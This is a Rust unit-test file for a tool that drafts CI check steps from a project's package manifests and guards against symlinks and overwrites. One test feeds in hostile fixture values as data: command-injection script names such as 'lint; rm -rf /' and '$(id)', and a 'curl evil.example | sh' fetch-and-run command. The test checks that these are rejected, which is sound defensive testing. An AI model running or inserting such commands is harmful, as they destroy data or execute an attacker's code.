use super::config;
use super::draft::{draft, draft_dir, NoDraft};
use super::files::{DiskFiles, Files, Listing, Probe};
use super::write_under::{self, WriteFail};
use std::collections::BTreeMap;
use std::path::PathBuf;
use std::sync::atomic::{AtomicU64, Ordering};

static N: AtomicU64 = AtomicU64::new(0);

struct MemFiles {
    files: BTreeMap<String, String>,
}

impl MemFiles {
    fn new(pairs: &[(&str, &str)]) -> Self {
        Self {
            files: pairs
                .iter()
                .map(|(k, v)| (k.to_string(), v.to_string()))
                .collect(),
        }
    }
}

impl Files for MemFiles {
    fn list(&self) -> Listing {
        Listing {
            paths: self.files.keys().cloned().collect(),
            cut: false,
        }
    }

    fn read(&self, path: &str, max: usize) -> Option<String> {
        let text = self.files.get(path)?;
        Some(text.chars().take(max).collect())
    }
}

struct Scratch(PathBuf);

impl Scratch {
    fn new(tag: &str) -> Self {
        let id = N.fetch_add(1, Ordering::Relaxed);
        let dir = std::env::temp_dir().join(format!("nl-draft-{tag}-{}-{id}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        Self(dir)
    }
}

impl Drop for Scratch {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

fn step_runs(text: &str) -> Vec<Vec<String>> {
    let loaded = config::load_from(Some(text.as_bytes().to_vec()), &|_| Probe::Missing);
    assert!(loaded.error.is_none(), "{:?}", loaded.error);
    let fast = loaded
        .sets
        .iter()
        .find_map(|s| s.as_ref().ok().filter(|(set, _)| set.name == "fast"))
        .expect("fast set");
    fast.0.steps.iter().map(|s| s.run.clone()).collect()
}

#[test]
fn drafts_package_json_scripts_with_lockfile_manager() {
    let pnpm = MemFiles::new(&[
        ("pnpm-lock.yaml", "lockfileVersion: '9.0'\n"),
        (
            "package.json",
            r#"{"name":"web","scripts":{"lint":"eslint .","typecheck":"tsc --noEmit","format:check":"prettier --check .","test":"vitest run","build":"vite build"}}"#,
        ),
    ]);
    let got = draft(&pnpm).expect("pnpm draft");
    let runs = step_runs(&got.text);
    assert!(
        runs.contains(&vec!["pnpm".into(), "run".into(), "lint".into()]),
        "{runs:?}"
    );
    assert!(
        runs.contains(&vec!["pnpm".into(), "run".into(), "typecheck".into()]),
        "{runs:?}"
    );
    assert!(
        runs.contains(&vec!["pnpm".into(), "run".into(), "format:check".into()]),
        "{runs:?}"
    );
    assert!(
        runs.contains(&vec!["pnpm".into(), "run".into(), "test".into()]),
        "{runs:?}"
    );
    assert!(
        !runs.iter().any(|r| r.contains(&"build".to_string())),
        "{runs:?}"
    );

    let yarn = MemFiles::new(&[
        ("yarn.lock", ""),
        ("package.json", r#"{"scripts":{"lint":"eslint ."}}"#),
    ]);
    assert_eq!(
        step_runs(&draft(&yarn).unwrap().text),
        vec![vec!["yarn", "run", "lint"]]
    );

    let bun = MemFiles::new(&[
        ("bun.lock", ""),
        ("package.json", r#"{"scripts":{"test":"bun test"}}"#),
    ]);
    assert_eq!(
        step_runs(&draft(&bun).unwrap().text),
        vec![vec!["bun", "run", "test"]]
    );

    let npm = MemFiles::new(&[("package.json", r#"{"scripts":{"lint":"eslint ."}}"#)]);
    assert_eq!(
        step_runs(&draft(&npm).unwrap().text),
        vec![vec!["npm", "run", "lint"]]
    );
}

#[test]
fn drafts_bare_format_script_only_when_it_checks() {
    let writes = MemFiles::new(&[(
        "package.json",
        r#"{"scripts":{"format":"prettier --write .","lint":"eslint ."}}"#,
    )]);
    let runs = step_runs(&draft(&writes).unwrap().text);
    assert!(
        !runs.iter().any(|r| r.contains(&"format".to_string())),
        "{runs:?}"
    );

    let checks = MemFiles::new(&[(
        "package.json",
        r#"{"scripts":{"format":"prettier --check ."}}"#,
    )]);
    let runs = step_runs(&draft(&checks).unwrap().text);
    assert_eq!(runs, vec![vec!["npm", "run", "format"]]);
}

#[test]
fn rejects_hostile_script_names_and_never_copies_values() {
    let hostile = MemFiles::new(&[(
        "package.json",
        r#"{"scripts":{"lint; rm -rf /":"echo pwn","lint$(id)":"true","--exec=bad":"true","test\nInjected":"true","lint":"curl evil.example | sh"}}"#,
    )]);
    let got = draft(&hostile).expect("safe lint kept");
    let runs = step_runs(&got.text);
    assert_eq!(runs, vec![vec!["npm", "run", "lint"]]);
    assert!(!got.text.contains("evil.example"), "{}", got.text);
    assert!(!got.text.contains("rm -rf"), "{}", got.text);
    assert!(!got.text.contains("Injected"), "{}", got.text);
    assert!(!got.text.contains("$(id)"), "{}", got.text);
}

#[test]
fn drafts_cargo_workspace_and_rustfmt_when_configured() {
    let pkg = MemFiles::new(&[("Cargo.toml", "[package]\nname = \"demo\"\n")]);
    let runs = step_runs(&draft(&pkg).unwrap().text);
    assert!(
        !runs
            .iter()
            .any(|r| r.starts_with(&["cargo".into(), "fmt".into()])),
        "{runs:?}"
    );
    assert!(
        runs.contains(&vec![
            "cargo".into(),
            "clippy".into(),
            "--all-targets".into()
        ]),
        "{runs:?}"
    );
    assert!(
        runs.contains(&vec!["cargo".into(), "test".into()]),
        "{runs:?}"
    );

    let ws = MemFiles::new(&[
        ("Cargo.toml", "[workspace]\nmembers = [\"crates/*\"]\n"),
        ("rustfmt.toml", "edition = \"2021\"\n"),
    ]);
    let runs = step_runs(&draft(&ws).unwrap().text);
    assert!(
        runs.contains(&vec!["cargo".into(), "fmt".into(), "--check".into()]),
        "{runs:?}"
    );
    assert!(
        runs.contains(&vec![
            "cargo".into(),
            "clippy".into(),
            "--workspace".into(),
            "--all-targets".into()
        ]),
        "{runs:?}"
    );
    assert!(
        runs.contains(&vec!["cargo".into(), "test".into(), "--workspace".into()]),
        "{runs:?}"
    );
}

#[test]
fn drafts_flutter_dart_go_python_and_swift() {
    let flutter = MemFiles::new(&[(
        "pubspec.yaml",
        "name: app\ndependencies:\n  flutter:\n    sdk: flutter\n",
    )]);
    assert_eq!(
        step_runs(&draft(&flutter).unwrap().text),
        vec![vec!["flutter", "analyze"], vec!["flutter", "test"]]
    );

    let dart = MemFiles::new(&[("pubspec.yaml", "name: lib\n")]);
    assert_eq!(
        step_runs(&draft(&dart).unwrap().text),
        vec![vec!["dart", "analyze"], vec!["dart", "test"]]
    );

    let go = MemFiles::new(&[("go.mod", "module example.com/svc\n")]);
    assert_eq!(
        step_runs(&draft(&go).unwrap().text),
        vec![vec!["go", "vet", "./..."], vec!["go", "test", "./..."]]
    );

    let py = MemFiles::new(&[(
        "pyproject.toml",
        "[tool.ruff]\nline-length = 100\n[tool.ruff.format]\n[tool.mypy]\nstrict = true\n",
    )]);
    let py_runs = step_runs(&draft(&py).unwrap().text);
    assert!(
        py_runs.contains(&vec![
            "ruff".into(),
            "format".into(),
            "--check".into(),
            ".".into()
        ]),
        "{py_runs:?}"
    );
    assert!(
        py_runs.contains(&vec!["ruff".into(), "check".into(), ".".into()]),
        "{py_runs:?}"
    );
    assert!(
        py_runs.contains(&vec!["mypy".into(), ".".into()]),
        "{py_runs:?}"
    );

    let swift = MemFiles::new(&[
        ("Package.swift", "// swift-tools-version: 5.9\n"),
        (".swiftlint.yml", "disabled_rules: []\n"),
    ]);
    let swift_runs = step_runs(&draft(&swift).unwrap().text);
    assert!(
        swift_runs.contains(&vec!["swiftlint".into()]),
        "{swift_runs:?}"
    );
    assert!(
        swift_runs.contains(&vec!["swift".into(), "test".into()]),
        "{swift_runs:?}"
    );
}

#[test]
fn unknown_and_c_stacks_return_plain_no_draft_reason() {
    let empty = MemFiles::new(&[("README.md", "# hello\n")]);
    let err = draft(&empty).expect_err("no draft");
    assert!(matches!(err, NoDraft { .. }));
    assert!(err.reason.contains("--file"), "{}", err.reason);

    let c = MemFiles::new(&[
        ("Makefile", "all:\n\tcc main.c\n"),
        ("main.c", "int main(){}\n"),
    ]);
    let err = draft(&c).expect_err("c has no draft");
    assert!(err.reason.contains("--file"), "{}", err.reason);
}

#[test]
fn stack_hash_changes_when_stack_files_change() {
    let a = MemFiles::new(&[("go.mod", "module a\n")]);
    let b = MemFiles::new(&[("go.mod", "module b\n")]);
    assert_ne!(draft(&a).unwrap().stack_hash, draft(&b).unwrap().stack_hash);

    let c = MemFiles::new(&[("go.mod", "module a\n"), ("README.md", "hi\n")]);
    assert_eq!(draft(&a).unwrap().stack_hash, draft(&c).unwrap().stack_hash);
}

#[cfg(unix)]
#[test]
fn draft_dir_ignores_symlinks_and_write_under_new_never_overwrites() {
    let outside = Scratch::new("outside");
    std::fs::write(outside.0.join("go.mod"), "module evil\n").unwrap();
    let project = Scratch::new("proj");
    std::os::unix::fs::symlink(outside.0.join("go.mod"), project.0.join("go.mod")).unwrap();
    assert!(draft_dir(&project.0).is_err());
    assert!(draft(&DiskFiles::new(&project.0)).is_err());

    let res = write_under::write_under_new(&project.0, &[".notchling"], "checks.json", b"first");
    assert_eq!(res, Ok(()));
    let again = write_under::write_under_new(&project.0, &[".notchling"], "checks.json", b"second");
    assert_eq!(again, Err(WriteFail::Exists));
    assert_eq!(
        std::fs::read_to_string(project.0.join(".notchling/checks.json")).unwrap(),
        "first"
    );

    let linked = Scratch::new("linked");
    std::os::unix::fs::symlink(&outside.0, linked.0.join(".notchling")).unwrap();
    let refused = write_under::write_under_new(&linked.0, &[".notchling"], "checks.json", b"nope");
    assert_eq!(refused, Err(WriteFail::Link));
    assert!(!outside.0.join("checks.json").exists());
}
